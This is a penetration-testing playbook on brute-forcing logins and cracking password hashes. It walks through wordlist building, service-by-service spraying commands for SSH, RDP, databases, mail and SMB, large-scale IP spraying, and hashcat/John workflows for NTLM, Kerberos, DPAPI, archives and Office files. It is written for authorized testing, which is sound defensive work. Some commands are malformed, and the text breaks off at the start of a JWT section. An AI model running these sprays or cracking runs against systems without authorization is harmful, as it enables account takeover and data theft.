## Brute-Force Field Playbook

**Global preconditions.** Only run against assets you own or are contractually authorized to test. Confirm before spraying: account-lockout policy (Windows/Samba/AD), rate limiting (fail2ban, ModSecurity, WAF), MFA, and monitoring/alerting that will page someone. Prefer a single password per account over many users (user=pass spray is what triggers lockouts). Never exceed a few attempts per account per hour unless the target has no lockout. Keep a live list of every credential you found; reuse it instead of re-deriving.

## Target profiling and default credentials

**When to use:** Immediately after identifying the technology (banner, page title, TLS cert, HTTP header) and before any dictionary attack.

1. Identify the exact product, version, and edition. Capture the raw banner:
```bash
nmap -sV -sC -p- --version-intensity 9 10.10.10.10
```
2. Search vendor defaults for that product/version. Reference corpora: `DefaultCreds-cheat-sheet`, `phenoelit.org/dpl/dpl.html`, `SecLists/Passwords/Default-Credentials/default-passwords.csv`, `WordList-Compendium`, `many-passwords.github.io`.
3. Extract the default table from the downloaded corpus and format it as `user:pass` pairs for direct use with the service tool in the relevant section below.
4. For embedded/network devices, check the router-defaults corpus (`192-168-1-1ip.mobi`, `datarecovery.com/rd/default-passwords/`) for the exact model.
5. Record which credential is confirmed default and whether the management plane is exposed.

## Wordlist sourcing

**When to use:** You need a base corpus and have no target-specific material yet.

1. Pull general-purpose corpora:
```bash
git clone --depth 1 https://github.com/danielmiessler/SecLists.git
git clone --depth 1 https://github.com/Dormidera/WordList-Compendium.git
git clone --depth 1 https://github.com/kaonashi-passwords/Kaonashi.git
git clone --depth 1 https://github.com/fssecur3/fuzzlists.git
git clone --depth 1 https://github.com/Karanxa/Bug-Bounty-Wordlists.git
```
2. Use `rockyou.txt` as the single highest-yield baseline for most online and offline targets.
3. Use `weakpass.com/wordlist/` and `wordlists.assetnote.io` for protocol-specific lists (SSH, HTTP, MySQL).
4. Use `hashkiller.io/listmanager` to build targeted lists (e.g. `mysql`, `wordpress`, `jenkins`) instead of generic mixes.
5. Check `crackstation.net` and `google/fuzzing` dictionaries for application fuzzing corpora.

## Custom wordlist generation

**When to use:** The target leaks its own vocabulary (blog, docs, JS bundles, product names) — a target-derived list outperforms rockyou.

1. Harvest words from the target's own web content:
```bash
cewl example.com -m 5 -w words.txt
```
2. Harvest tokens from a list of URLs (tokens, paths, identifiers):
```bash
cat /path/to/urls.txt | tok
```
3. Harvest strings from JavaScript bundles:
```bash
cat /path/to/js-urls.txt | python3 getjswords.py
```
4. Generate variations from known victim facts (names, years, city, employer) with CUPP:
```bash
python3 cupp.py -h
```
5. Generate combinatorial variations from a seed set with Wister (cap combinations to keep the list usable):
```bash
python3 wister.py -w jane doe 2022 summer madrid 1998 -c 1 2 3 4 5 -o wordlist.lst
```
6. Generate keyboard walks / charset permutations with Crunch:
```bash
crunch 4 6 0123456789ABCDEF -o crunch1.txt
crunch 4 4 -f /usr/share/crunch/charset.lst mixalpha
crunch 6 8 -t ,@@^^%%
```
7. Generate keyboard-walk candidates with kwprocessor:
```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```
8. Mutate an existing list with John rules and export the result:
```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt
```
9. Merge the target-derived list ahead of rockyou in the password file so the cheap candidates are tried first.

## Internet-wide spraying at scale

**When to use:** You are asked to check exposure across a large owned IP range (shadow IT, asset inventory) — not against third-party space. Scale changes the failure mode: noise, lockouts, and runaway traffic matter more than hit rate.

1. Generate candidate IPs, excluding private, link-local, benchmarking, multicast, cloud-heavy, and government ranges. Excluded CIDRs to enforce: `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `100.64.0.0/10`, `127.0.0.0/8`, `0.0.0.0/8`, `169.254.0.0/16`, `198.18.0.0/15`, `224.0.0.0/4` and above, plus `/8` blocks `3`, `6`, `7`, `11`, `15`, `16`, `21`, `22`, `26`, `28`, `29`, `30`, `33`, `55`, `56`, `214`, `215`.
2. Keep the target set in an explicit allowlist file and filter every generated IP against it before any connection attempt.
3. Probe the service port first with a short connect timeout (~2s); only attempt logins when the port answers.
4. Constrain concurrency to a low multiple of worker count and cap per-host attempts; a worker should abandon a host after a small number of failures rather than hammer it.
5. Prefer a small built-in credential set for known service defaults (FTP/21, MySQL/3306, PostgreSQL/5432, HTTP/80 admin panels) over a full wordlist.
6. Alerting: log every successful authentication with service, IP, username, and timestamp so findings are reproducible after the fact.

## phpMyAdmin path and version spray

**When to use:** You found an HTTP service on 80/8080 that may be phpMyAdmin behind a nonstandard path, and the DBMS is reachable.

1. Probe candidate paths and detect PMA markers in the response: `pmahomme` theme, `phpmyadmin.css`, `navigation.php`.
2. For a detected instance, request `GET /index.php?lang=en` and confirm the login form is served.
3. Read the CSS version to branch authentication behavior: `phpmyadmin.css?v=X.Y.Z`.
4. Branch on version: 4.9 requires `POST` with `server=1`, a CSRF token, and the same credential pair as the form; other versions use the standard form POST.
5. Keep attempts to a handful of high-probability credentials; PMA sits behind the same WAF rules as the site.

## Service credential spraying

**When to use:** You have identified a listening authentication service and need the right tool/port combination.

**Tool matrix (data only):**

| Service | Port | Primary tool | Alt tools |
|---|---|---|---|
| AFP | 548 | nmap `afp-brute` | msf `afp_login` |
| AJP | 8009 | nmap `ajp-brute` | — |
| AMQP | 5672 | legba `amqp` | — |
| Cassandra/Scylla | 9042/9160 | legba `scylla` | nmap `cassandra-brute` |
| ClickHouse | 9000 | bruter | — |
| CouchDB | 5984 | hydra `http-get` | msf `couchdb_login` |
| Docker Registry | 5000 | hydra `https-get` | — |
| Elasticsearch | 9200 | hydra `http-get` | — |
| FTP | 21 | hydra | ncrack, medusa, legba |
| HTTP basic/form | 80/443 | hydra `http-get`/`http-post-form` | medusa, legba, wfuzz |
| IMAP | 143/993 | hydra `imap` | nmap `imap-brute`, legba |
| IRC | 6667 | nmap `irc-brute` | `irc-sasl-brute` |
| iSCSI | 3260 | nmap `iscsi-brute` | — |
| LDAP | 389/636 | nmap `ldap-brute` | legba `ldap` |
| MQTT | 1883 | legba `mqtt` | ncrack |
| MongoDB | 27017 | nmap `mongodb-brute` | msf `mongodb_login`, legba |
| MSSQL | 1433 | crackmapexec `mssql` | hydra, medusa, nmap, msf, mssqlpwner |
| MySQL | 3306 | hydra `mysql` | msf, medusa, legba |
| Oracle | 1521 | patator `oracle_login` | odat, msf, nmap |
| POP3 | 110/995 | hydra `pop3` | legba `pop3` |
| PostgreSQL | 5432 | hydra `postgres` | ncrack, patator, nmap, msf |
| PPTP | 1723 | thc-pptp-bruter | — |
| RDP | 3389 | ncrack `rdp` | hydra, legba |
| Redis | 6379 | msf `redis_login` | nmap, hydra, legba |
| Rexec/Rlogin/Rsh | 512/513/514 | hydra `rexec://` | — |
| Rsync | 873 | nmap `rsync-brute` | — |
| RTSP | 554 | hydra `rtsp` | — |
| SFTP/SSH | 22 | hydra `ssh` | ncrack, medusa, patator, legba |
| SNMP | 161/udp | onesixtyone | nmap `snmp-brute`, hydra |
| SMB | 445 | nmap `smb-brute` | hydra, legba |
| SMTP | 25/587 | hydra `smtp` | legba `smtp` |
| SOCKS5 | 1080 | nmap `socks-brute` | legba `socks5` |
| STOMP | 61613 | legba `stomp` | — |
| Telnet | 23 | hydra `telnet` | ncrack, medusa, legba |
| VNC | 5900/5901 | hydra `vnc` | medusa, ncrack, patator, nmap, msf |
| WinRM | 5985/5986 | crackmapexec `winrm` | — |

1. Run the service-specific nmap scripts first — they are the least noisy and detect protocol banners:
```bash
nmap -p 548 --script afp-brute
nmap --script ajp-brute -p 8009
nmap --script cassandra-brute -p 9160
nmap -sV --script imap-brute -p 143
nmap -sV --script irc-brute,irc-sasl-brute --script-args userdb=/path/users.txt,passdb=/path/pass.txt -p 6667
nmap -sV --script iscsi-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 3260
nmap --script ldap-brute -p 389
nmap -sV --script mongodb-brute -n -p 27017
nmap --script redis-brute -p 6379
nmap -sV --script rsync-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 873
nmap --script smb-brute -p 445
nmap -sU --script snmp-brute [--script-args snmp-brute.communitiesdb= ]
nmap -sV --script pgsql-brute --script-args userdb=/var/usernames.txt,passdb=/var/passwords.txt -p 5432
```
2. Add Metasploit auxiliary scanners when the target supports it (set `BLANK_PASSWORDS`, `USER_AS_PASS`, `USER_FILE`, `PASS_FILE`):
```bash
msf> use auxiliary/scanner/afp/afp_login
msf> set BLANK_PASSWORDS true
msf> set USER_AS_PASS true
msf> set PASS_FILE
msf> set USER_FILE
msf> run
msf> use auxiliary/scanner/couchdb/couchdb_login
msf> use auxiliary/scanner/mongodb/mongodb_login
msf> use auxiliary/scanner/redis/redis_login
msf> use auxiliary/scanner/snmp/snmp_login
msf> use auxiliary/scanner/vnc/vnc_login
msf> set RHOSTS
msf> set PASS_FILE /usr/share/metasploit-framework/data/wordlists/passwords.lst
```
3. Hydrate nmap script args explicitly so results are reproducible:
```bash
nmap --script smb-brute -p 445
nmap --script oracle-brute -p 1521 --script-args oracle-brute.sid=
nmap -p 1433 --script ms-sql-brute --script-args mssql.domain=DOMAIN,userdb=customuser.txt,passdb=custompass.txt,ms-sql-brute.brute-windows-accounts
```
4. Snap / Nmap version prerequisite: `snmp-brute` and `imap-brute` are UDP/TCP version-detected; run with `-sV` so the script selects the right transport.

## FTP, Telnet, and legacy cleartext services

**When to use:** Classic cleartext services on legacy hosts; no encryption, so also interceptable.

1. Spray with hydra, then escalate to ncrack for reliability, then medusa as a fallback:
```bash
hydra -l root -P passwords.txt [-t 32] ftp
ncrack -p 21 --user root -P passwords.txt [-T 5]
medusa -u root -P 500-worst-passwords.txt -h -M ftp
hydra -l root -P passwords.txt [-t 32] telnet
ncrack -p 23 --user root -P passwords.txt [-T 5]
medusa -u root -P 500-worst-passwords.txt -h -M telnet
```
2. For Telnet with unknown banners, pin the prompts and stop at the first success:
```bash
legba telnet \
--username admin \
--password wordlists/passwords.txt \
--target localhost:23 \
--telnet-user-prompt "login: " \
--telnet-pass-prompt "Password: " \
--telnet-prompt ":~$ " \
--single-match
```
3. Lower `-t` (parallel tasks) on hosts with fail2ban; `[-t 32]` is an upper bound, not a default.

## SSH and key-based access

**When to use:** SSH is open and you have either a password list, a known username, or a private key collection.

1. Password spray with modest parallelism:
```bash
hydra -l root -P passwords.txt [-t 32] ssh
ncrack -p 22 --user root -P passwords.txt [-T 5]
medusa -u root -P 500-worst-passwords.txt -h -M ssh
patator ssh_login host= port=22 user=root 0=/path/passwords.txt password=FILE0 -x ignore:mesg='Authentication failed'
legba ssh --username admin --password wordlists/passwords.txt --target localhost:22
```
2. Try every key in a directory (faster and quieter than password spray):
```bash
legba ssh --username admin --password '@/some/path/*' --ssh-auth-mode key --target localhost:22
legba sftp --username admin --password '@/some/path/*' --ssh-auth-mode key --target localhost:22
```
3. Weak/predictable PRNG keys (pre-built weak-key corpora exist, e.g. Debian-ssh key sets) are recoverable offline:
```bash
# targeted key brute force against a known weak-PRNG keyspace
ssh-keybrute -f keyspace.txt -i10.10.10.10 -p 22
```
4. Precondition: weak-PRNG key recovery only applies to firmware/OpenSSL builds with the known seeding flaw; verify the build/version before investing time.

## HTTP authentication (basic, NTLM, form, CMS)

**When to use:** The web app gates content behind a login; you need the correct mode and success/failure signature.

1. HTTP Basic — probe the protected path with a known marker for failure:
```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/passwords.lst sizzle.htb.local http-get /certsrv/
# Use https-get mode for https
medusa -h -u -P -M http -m DIR:/path/to/auth -T 10
legba http.basic --username admin --password wordlists/passwords.txt --target http://localhost:8888/
```
2. HTTP NTLM — supply domain and workstation; `ntlm1` = NTLMv1, `ntlm2` = NTLMv2:
```bash
legba http.ntlm1 --domain example.org --workstation client --username admin --password wordlists/passwords.txt --target https://localhost:8888/
legba http.ntlm2 --domain example.org --workstation client --username admin --password wordlists/passwords.txt --target https://localhost:8888/
```
3. HTTP POST form — the third field is the failure signature; wrong signature = false "success":
```bash
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/passwords.lst domain.htb http-post-form "/path/index.php:name=^USER^&password=^PASS^&enter=Sign+in:Login name or password is incorrect" -V
# For https switch http-post-form to https-post-form
```
4. Confirm the failure signature manually before launching: submit a deliberately bad password and capture the exact error string; never leave the `:failure` part empty.
5. CMS-specific login detection, then generic spray:
```bash
cmsmap -f W/J/D/M -u a -p a https://wordpress.com
```
6. Use wfuzz for directory/param fuzzing when login pages are dynamic and form spraying fails; keep concurrency low to avoid WAF bans.

## Databases (MySQL, PostgreSQL, MSSQL, MongoDB, Oracle, ClickHouse, Cassandra, CouchDB, Elasticsearch, Docker Registry)

**When to use:** You need DB admin access or app-level DB credentials; note that successful DB logins often grant RCE via `INTO OUTFILE`, UDF, or extensions.

1. MySQL:
```bash
hydra -L usernames.txt -P pass.txt mysql
msf> use auxiliary/scanner/mysql/mysql_login; set VERBOSE false
medusa -h -u -P -t -M mysql
legba mysql --username root --password wordlists/passwords.txt --target localhost:3306
```
2. PostgreSQL:
```bash
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt postgres
medusa -h –U /root/Desktop/user.txt –P /root/Desktop/pass.txt –M postgres
ncrack –v –U /root/Desktop/user.txt –P /root/Desktop/pass.txt :5432
patator pgsql_login host= user=FILE0 0=/root/Desktop/user.txt password=FILE1 1=/root/Desktop/pass.txt
use auxiliary/scanner/postgres/postgres_login
legba pgsql --username admin --password wordlists/passwords.txt --target localhost:5432
```
3. MSSQL — use the NetBIOS name as the domain. Precondition: large password lists can lock accounts.
```bash
crackmapexec mssql -d -u usernames.txt -p passwords.txt
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt mssql
medusa -h –U /root/Desktop/user.txt –P /root/Desktop/pass.txt –M mssql
msf> use auxiliary/scanner/mssql/mssql_login #Be careful, you can block accounts. If you have a domain set it and use USE_WINDOWS_ATHENT
```
4. MSSQL via ticket/hash corpora:
```bash
mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt
mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt
mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt
mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt
mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt
legba mssql --username SA --password wordlists/passwords.txt --target localhost:1433
```
5. MongoDB / CouchDB / Elasticsearch / Docker Registry / ClickHouse / Cassandra / Scylla:
```bash
legba mongodb --target localhost:27017 --username root --password data/passwords.txt
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/passwords.lst localhost -s 5984 http-get /
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/passwords.lst localhost -s 9200 http-get /
hydra -L /usr/share/brutex/wordlists/simple-users.txt -P /usr/share/brutex/wordlists/passwords.lst 10.10.10.10 -s 5000 https-get /v2/
bruter clickhouse -u default -p passwords.txt localhost:9000
legba scylla --username cassandra --password wordlists/passwords.txt --target localhost:9042
```
6. Oracle — `patator` needs the Oracle client libraries; install with `pip3 install cx_Oracle --upgrade`:
```bash
patator oracle_login sid= host= user=FILE0 password=FILE1 0=users-oracle.txt 1=pass-oracle.txt -x ignore:code=ORA-01017
./odat.py passwordguesser -s $SERVER -d $SID
./odat.py passwordguesser -s $MYSERVER -p $PORT --accounts-file accounts_multiple.txt
msf> use admin/oracle/oracle_login
msf> set RHOSTS
msf> set RPORT 1521
msf> set SID
msf> use scanner/oracle/oracle_login
msf> set RHOSTS
msf> set RPORTS 1521
msf> set SID
legba oracle --target localhost:1521 --oracle-database SYSTEM --username admin --password data/passwords.txt
```
7. Oracle offline hash cracking (applies to Oracle 11.1.0.6, 11.1.0.7, 11.2.0.1, 11.2.0.2, 11.2.0.3 only):
```bash
nmap -p1521 --script oracle-brute-stealth --script-args oracle-brute-stealth.sid=DB11g -n 10.11.21.30
```

## Mail and messaging (SMTP, IMAP, POP3, MQTT, AMQP, STOMP, IRC)

**When to use:** Mail or broker services are exposed; SMTP spray is a common route to account takeover and phishing relay.

1. SMTP / IMAP / POP3:
```bash
hydra -l -P /path/to/passwords.txt smtp -V
hydra -l -P /path/to/passwords.txt -s 587 -S -v -V #Port 587 for SMTP with SSL
legba smtp --username admin@example.com --password wordlists/passwords.txt --target localhost:25 [--smtp-mechanism ]
hydra -l USERNAME -P /path/to/passwords.txt -f imap -V
hydra -S -v -l USERNAME -P /path/to/passwords.txt -s 993 -f imap -V
legba imap --username user --password data/passwords.txt --target localhost:993
hydra -l USERNAME -P /path/to/passwords.txt -f pop3 -V
hydra -S -v -l USERNAME -P /path/to/passwords.txt -s 995 -f pop3 -V
legba pop3 --username admin@example.com --password wordlists/passwords.txt --target localhost:110
legba pop3 --username admin@example.com --password wordlists/passwords.txt --target localhost:995 --pop3-ssl
```
2. Brokers:
```bash
legba mqtt --target 127.0.0.1:1883 --username admin --password wordlists/passwords.txt
ncrack mqtt://127.0.0.1 --user test –P /root/Desktop/pass.txt -v
legba amqp --target localhost:5672 --username admin --password data/passwords.txt [--amql-ssl]
legba stomp --target localhost:61613 --username admin --password data/passwords.txt
bruter smpp -u smppclient1 -p passwords.txt localhost:2775
```
3. AMQP/STOMP credential success often implies message-queue access — enumerate queues/exchanges next.

## Remote access and session services (RDP, VNC, WinRM, PPTP, Rexec/Rlogin/Rsh, SOCKS5, RTSP, SNMP, SMB)

**When to use:** A management or lateral-movement channel is exposed.

1. RDP / WinRM:
```bash
ncrack -vv --user -P pwds.txt rdp://
hydra -V -f -L -P rdp://
legba rdp --target localhost:3389 --username admin --password data/passwords.txt [--rdp-domain ] [--rdp-ntlm] [--rdp-admin-mode] [--rdp-auto-logon]
crackmapexec winrm -d -u usernames.txt -p passwords.txt
```
2. VNC — VNC has no username in most implementations, so password-only spraying is the norm:
```bash
hydra -L /root/Desktop/user.txt –P /root/Desktop/pass.txt -s vnc
medusa -h –u root -P /root/Desktop/pass.txt –M vnc
ncrack -V --user root -P /root/Desktop/pass.txt :>POR>T
patator vnc_login host= password=FILE0 0=/root/Desktop/pass.txt –t 1 –x retry:fgep!='Authentication failure' --max-retries 0 –x quit:code=0
nmap -p 5900,5901 --script vnc-brute --script-args brute.credfile=wordlist.txt
legba vnc --target localhost:5901 --password data/passwords.txt
```
3. PPTP (bruter package installs from `http.kali.org/pool/main/t/thc-pptp-bruter/`):
```bash
sudo dpkg -i thc-pptp-bruter*.deb #Install the package
cat rockyou.txt | thc-pptp-bruter –u
```
4. Rexec/Rlogin/Rsh — trusted-host style auth; these escalate to remote command execution:
```bash
hydra -l -P rexec:// -v -V
hydra -l -P rlogin:// -v -V
hydra -L rsh:// -v -V
```
5. SOCKS5 proxy discovery — brute the proxy, then use it as a pivot. Set an explicit timelimit:
```bash
nmap -vvv -sCV --script socks-brute --script-args userdb=users.txt,passdb=/usr/share/seclists/Passwords/xato-net-10-million-passwords-1000000.txt,unpwndb.timelimit=30m -p 1080
legba socks5 --target localhost:1080 --username admin --password data/passwords.txt
legba socks5 --target localhost:1080 --username admin --password data/passwords.txt --socks5-address 'internal.company.com' --socks5-port 8080
```
6. RTSP / SNMP / SMB:
```bash
hydra -l root -P passwords.txt rtsp
onesixtyone -c /usr/share/metasploit-framework/data/wordlists/snmp_default_pass.txt
hydra -P /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt target.com snmp
hydra -l Administrator -P words.txt 192.168.1.12 smb -t 1
legba smb --target share.company.com --username admin --password data/passwords.txt [--smb-workgroup ] [--smb-share ]
```

## Online hash lookup before offline cracking

**When to use:** You hold a hash and want to save GPU hours — look it up first, then crack.

1. Check whether the hash type is already known from context; identify it if not:
```bash
hash-identifier
```
2. Query public lookup services for the hash (MD5, SHA1, NTLM, MySQL5, SHA256, SHA512, MSCHAPv2/PPTP/NetNTLM with any challenge): hashtoolkit, onlinehashcrack, crackstation, md5decrypt, gpuhash.me, hashes.org, cmd5.org, hashkiller.co.uk, md5online, reverse-hash-lookup.
3. Only then escalate to Hashcat/John locally. Note the legal boundary: submitting client hashes to third-party services may violate confidentiality terms — check engagement scope first.

## Hashcat attack selection

**When to use:** You have a hash file and need the cheapest attack that covers the target password population.

1. Determine the mode from the hash prefix, not from the file extension:
```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```
2. Wordlist attack with rules (mode 0) is the default first pass:
```bash
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```
3. Combinator attack (mode 1) — left list × right list; `-j`/`-k` add fixed chars:
```bash
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```
4. Mask attack (mode 3) when the password shape is known:
```bash
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?1
```
5. Multi-length masks via `.hcmask` file:
```
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
```
```bash
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```
6. Wordlist+mask (mode 6) and mask+wordlist (mode 7):
```bash
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```
7. Rule files are executed left-to-right and substitutions are case-sensitive byte comparisons; a rule like `sa@` is a no-op on an uppercase `A`. Validate unfamiliar rules before burning GPU time:
```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
hashcat-rosetta masks.hcmask --verify-masks
```
8. Measure real candidate yield with debug logs. Always set `--debug-file` explicitly (Hashcat otherwise writes to `hashcat.debugfile` in the profile dir); debug files open in append mode and contain plaintext — rotate and protect them:
```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```
9. Rank candidates (not rules) when trimming: frequently applied rules often collapse many inputs onto duplicate candidates. Copy the highest-value rules into a smaller file, rerun, compare reports.

## Grammar-driven combinator attacks for Office documents

**When to use:** An encrypted Office document (xlsx/docx/xls) was obtained during an authorized assessment and its password follows a known grammar; this is offline guessing with no lockout.

1. Extract the verifier with `office2john.py` (from the John the Ripper source tree):
```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```
2. Select the mode from the extracted prefix, not the extension: `$office$*2007*`→9400, `$office$*2010*`→9500, `$office$*2013*`→9600, legacy `$oldoffice$0/$1`→9700, `$oldoffice$3/$4`→9800.
3. Materialize the independently enumerable prefix component (numbers0–99 here; replace with assessment evidence) and pair it with a wordlist:
```bash
while IFS= read -r word; do
for number in $(seq 0 99); do
printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
done
done wordsAndNumbers.txt
```
4. Run the combinator attack for the legacy record type shown; change the mode for other formats:
```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```
5. Precondition: this does not decrypt the document; the mode must match the record type exactly or the run silently finds nothing.

## Target-trained cracking pipelines (hate_crack)

**When to use:** A generic wordlist pass has cracked some hashes and you want candidates derived from the target's own password style instead of broad spray.

1. Clone with submodules and build (existing clones need `git submodule update --init --recursive`):
```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```
2. Train a PCFG grammar from target plaintexts, then set `pcfgRuleset` in `config.json` and pick menu 20 (PCFG) or 21 (PRINCE-LING); bound them with `pcfgMaxCandidates` and `pcfgPrinceLingMaxCandidates`:
```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
```
3. Spoonman (menu 22) mines rules backwards from a plaintext corpus (including the session `.out` file); start at the top-50%-coverage tier. Hashcat accepts at most 31 functions per rule and position alphabets only address indices 0–35.
4. Choose one generator per evidence type — OMEN (13) trains a character-transition model from a password list; Markov (15) builds a `.hcstat2` table; N-gram (16) feeds prose corpora (gzip supported, default group size 3). These are alternatives, not duplicates.
5. Permutation (17) reorders every character of each input word — 8 characters produce 8! = 40320 orderings. Combipow (19) refuses more than 63 input lines.
6. Hybrid (7) tries cheap `?s?d` decorations before broad `?a` masks; bound it with `hcatHybridMaxRuntime`.
7. LLM-generated candidates (menu 12 →3) require a locally served Ollama model; it is not pulled automatically:
```
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```
8. `OLLAMA_NO_CLOUD=true` rejects cloud-tagged models and offsite endpoints; a localhost endpoint alone is insufficient because Ollama can proxy a `-cloud` model remotely, and prompts may contain recovered plaintexts. Verify the inference path before sending client data.
9. Compare LLM yield against cheaper rule/mask passes before allocating a larger budget.

## Archive and document cracking (ZIP, 7z, PDF, Office, KeePass, PFX, XLSX)

**When to use:** You hold an encrypted local file and want the plaintext.

1. ZIP — quick dictionary pass, then the John pipeline, then Hashcat on the `$zip2$` record (mode 13600):
```bash
sudo apt-get install fcrackzip
fcrackzip -u -D -p '/usr/share/wordlists/rockyou.txt' chall.zip
zip2john file.zip > zip.john
john zip.john
hashcat.exe -m 13600 -a 0 .\hashzip.txt .\wordlists\rockyou.txt
.\hashcat.exe -m 13600 -i -a 0 .\hashzip.txt #Incremental attack
```
2. ZIP known-plaintext attack with bkcrack — precondition: you know ≥12 bytes of the pre-encryption stream, including 8 contiguous bytes, and entries use ZipCrypto:
```bash
bkcrack -L encrypted.zip # identify ZipCrypto and Store/Deflate entries
# Stored member: known.txt contains the member's original bytes (or a known prefix).
bkcrack -C encrypted.zip -c entry.txt -p known.txt
# Deflated member: matching.zip must contain the same compressed stream.
bkcrack -C encrypted.zip -c entry.txt -P matching.zip -p entry.txt
# Replace KEY0..KEY2 with the three recovered keys; assumes entries share a password.
bkcrack -C encrypted.zip -k KEY0 KEY1 KEY2 -D decrypted.zip
```
3. Note: for DEFLATE entries, knowing the original file is insufficient — you need matching compressed bytes, which depend on compressor and settings. A stored (uncompressed) entry exposes original bytes directly.
4. 7z:
```bash
cat /usr/share/wordlists/rockyou.txt | 7za t backup.7z
wget https://raw.githubusercontent.com/magnumripper/JohnTheRipper/bleeding-jumbo/run/7z2john.pl
apt-get install libcompress-raw-lzma-perl
./7z2john.pl file.7z > 7zhash.john
```
5. PDF:
```bash
apt-get install pdfcrack
pdfcrack encrypted.pdf -w /usr/share/wordlists/rockyou.txt
sudo apt-get install qpdf
qpdf --password= --decrypt encrypted.pdf plaintext.pdf
```
6. KeePass — `-k` supplies the keyfile, required when the DB uses a file as credential:
```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k file.kdbx > hash # The keepass is also using a file as a needed credential
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```
7. PFX/PKCS#12:
```bash
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```
8. Office column protection (xlsx sheet protection is a UI flag, not encryption):
```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like:
# Remove that line and rezip the file
zip -r file.xls .
```

## Windows / Kerberos offline cracking

**When to use:** You captured an NTLM hash, Kerberoast output, or a DPAPI master key.

1. NTLM — format `USUARIO:ID:HASH_LM:HASH_NT:::`:
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes
hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```
2. Kerberoasting — crack `krb5tgs` tickets; hashcat mode 13100. Use `--force` only when the ticket uses an unsupported algorithm:
```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```
3. MySQL hash form for John: `$mysqlna$`:
```
:$mysqlna$ *
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```
4. PGP/GPG private key:
```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```
5. DPAPI master key — convert first with the John script, then crack:
```bash
python3 DPAPImk2john.py masterkey.bin > dpapi.hash
john --wordlist=/usr/share/wordlists/rockyou.txt dpapi.hash
```

## JWT secret cracking

**When to use:** A JWT uses a symmetric algorithm (HS256/HS384/HS512) and the signature must validate; you need the signing secret.

1. Confirm the algorithm is symmetric. `alg: none` and RS/ES tokens are not secret-crackable — use jwt_tool to test `none` and key-confusion instead:
```bash
python3 jwt_tool.py -t <jwt> -C -p <candidate>
```
2. Crack HS256 with Hashcat (mode 16500) or John (`--format=HMAC-SHA256`):
```bash
